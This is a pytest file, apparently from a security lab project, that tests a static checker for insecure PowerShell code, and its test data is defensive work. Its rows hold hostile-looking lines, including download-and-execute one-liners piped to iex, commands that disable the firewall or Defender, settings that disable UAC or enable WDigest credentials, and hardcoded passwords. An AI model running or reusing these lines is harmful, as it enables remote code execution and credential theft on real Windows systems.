"""PowerShell 스크립트 검사."""

import random
import time

import pytest

from lab.any_tool import tool_for_text
from lab.code_check import SAMPLES, check_code

HEAD = "param([string]$Name, [int]$Count, [ValidateSet('a', 'b')][string]$Mode)\n"


def found(text, name="a.ps1"):
    result = check_code(text, name)
    assert not result.error and result.lang == "ps"
    return [(i.key, i.severity) for i in sorted(result.issues, key=lambda i: i.line)]


@pytest.mark.parametrize("row, key, severity", [
    ('Invoke-Expression "Get-Service $Name"', "cmdi", "중간"), ('Invoke-Expression "Get-Service $Count"', "", ""), ('iex "Get-Service $Mode"', "", ""), ("Invoke-Expression 'Get-Date'", "", ""), ('# Invoke-Expression "x $Name"', "", ""),
    ('Write-Host "use Invoke-Expression $Name"', "", ""), ('$x = $Request.Query.Name\nInvoke-Expression "Get-Item $x"', "cmdi", "높음"), ("[scriptblock]::Create($Name)", "cmdi", "중간"), ('cmd /c "ping $Name"', "cmdi", "중간"),
    ("iwr https://a.example/x.ps1 | iex", "pipeshell", "중간"), ("iex ((New-Object Net.WebClient).DownloadString('https://a.example/x.ps1'))", "pipeshell", "중간"),
    ('Invoke-Sqlcmd -Query "SELECT * FROM a WHERE b = \'$Name\'"', "sqli", "중간"), ('Invoke-Sqlcmd -Query "SELECT * FROM a WHERE b = $Count"', "", ""), ('$q = "SELECT * FROM a WHERE b = \'$Name\'"\n$command.CommandText = $q', "sqli", "중간"),
    ('$command.CommandText = "SELECT * FROM a WHERE b = \'$($Request.Body.name)\'"', "sqli", "높음"), ("$command.CommandText = 'SELECT * FROM a WHERE b = @b'", "", ""), ('Get-CimInstance -Query "SELECT * FROM Win32_Volume WHERE Name = \'$Name\'"', "", ""),
    ("Invoke-RestMethod https://a.example -SkipCertificateCheck", "tls", "중간"), ("Invoke-RestMethod https://localhost:8443 -SkipCertificateCheck", "", ""), ("[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }", "tls", "중간"),
    ('$p = ConvertTo-SecureString "pX93kd02ks" -AsPlainText -Force', "secret", "높음"), ("$p = ConvertTo-SecureString $Name -AsPlainText -Force", "", ""), ('$DbPassword = "pX93kd02ks"', "secret", "높음"), ('$DbPassword = "<비밀번호>"', "", ""),
    ('icacls C:\\a /grant "Everyone:F"', "openmode", "중간"), ('icacls C:\\a /grant "shop:F"', "", ""), ("Set-ExecutionPolicy Bypass", "execpolicy", "낮음"), ("Set-ExecutionPolicy Bypass -Scope Process", "", ""), ("Set-ExecutionPolicy RemoteSigned", "", ""),
    ("Set-NetFirewallProfile -All -Enabled False", "defense", "중간"), ("Add-MpPreference -ExclusionPath 'C:\\'", "defense", "중간"), ("Add-MpPreference -ExclusionPath 'C:\\shop\\cache'", "", ""),
    ("Set-Item WSMan:\\localhost\\Client\\TrustedHosts -Value '*'", "remoting", "중간"), ("Invoke-WebRequest http://a.example/x.exe -OutFile x.exe", "plainget", "중간"), ("Invoke-WebRequest https://a.example/x.exe -OutFile x.exe", "", ""),
    ("$password = Get-Random -Minimum 100000", "token", "중간"), ("$wait = Get-Random -Minimum 1", "", ""), ("$hash = [Security.Cryptography.MD5]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes($password))", "storage", "중간"),
    ("<#\niex $Name\n#>", "", ""), ("$text = @'\niex $Name\n'@", "", ""),
])
def test_lines(row, key, severity):
    assert found(HEAD + row + "\n") == ([(key, severity)] if key else [])


def test_test_files_and_guess():
    row = '$password = ConvertTo-SecureString "pX93kd02ks" -AsPlainText -Force\nInvoke-Expression "x $Name"\n'
    assert found(HEAD + row, "a.Tests.ps1") == [("secret", "낮음")]
    assert tool_for_text(SAMPLES["ps"]) == "code_checker" and check_code(SAMPLES["ps"]).lang == "ps"
    assert check_code("<?php\n$a = Get-Item;\n").lang == "php"


def test_sample_broken_and_large_files():
    issues = check_code(SAMPLES["ps"]).issues
    assert len({i.key for i in issues}) == 10 and all(i.good and i.why for i in issues) and "3f9c1e77" not in " ".join(i.source for i in issues)
    dice, text = random.Random(10), SAMPLES["ps"] + HEAD + "$x = @\"\na\n\"@\n"
    for _ in range(150):
        a, b = sorted(dice.randrange(len(text)) for _ in range(2))
        check_code(text[:a] + text[b:], "a.ps1")
    for piece in ('"', "'", "<#", "#", "@\"\n", "`", "param(", "$a=", "$a = \"$a\"\n", "iex ", "iex $Name\n", "cmd /c \"", "-Query \"", "-Query $a ", "$q = \"select $Name\"\n$c.CommandText = $q\n", "function a(", "[int]", "$(", "MD5.Create()", "icacls Everyone", "{", "ConvertTo-SecureString "):
        start = time.time()
        check_code(HEAD + piece * (200_000 // len(piece)), "a.ps1")
        assert time.time() - start < 6, piece


@pytest.mark.parametrize("line, wrong", [
    ("Set-SmbServerConfiguration -RequireSecuritySignature $false -Force", True), ("Set-SmbServerConfiguration -RequireSecuritySignature $true -Force", False),
    ("Set-SmbClientConfiguration -EnableInsecureGuestLogons $true -Force", True), ("Set-ItemProperty $lsa LmCompatibilityLevel 1 -Type DWord", True),
    ("Set-ItemProperty -Path $lsa -Name 'LmCompatibilityLevel' -Value 2", True), ("New-ItemProperty $lsa -Name LmCompatibilityLevel -PropertyType DWord -Value 5", False),
    ("Set-ItemProperty $key EnableMulticast 0 -Type DWord", False), ("Set-ItemProperty $key -Name EnableMulticast -Value 1", True),
    ("Set-ItemProperty $key -Name EnableLUA -Value 0", True), ("Set-ItemProperty $key -Name EnableLUA -Value 1", False),
    ("Set-ItemProperty $key -Name UseLogonCredential -Value 1", True), ("# Set-ItemProperty $key -Name EnableLUA -Value 0", False),
])
def test_loosened_windows(line, wrong):
    assert ("looser" in {i.key for i in check_code(line + "\n", lang="ps").issues}) == wrong
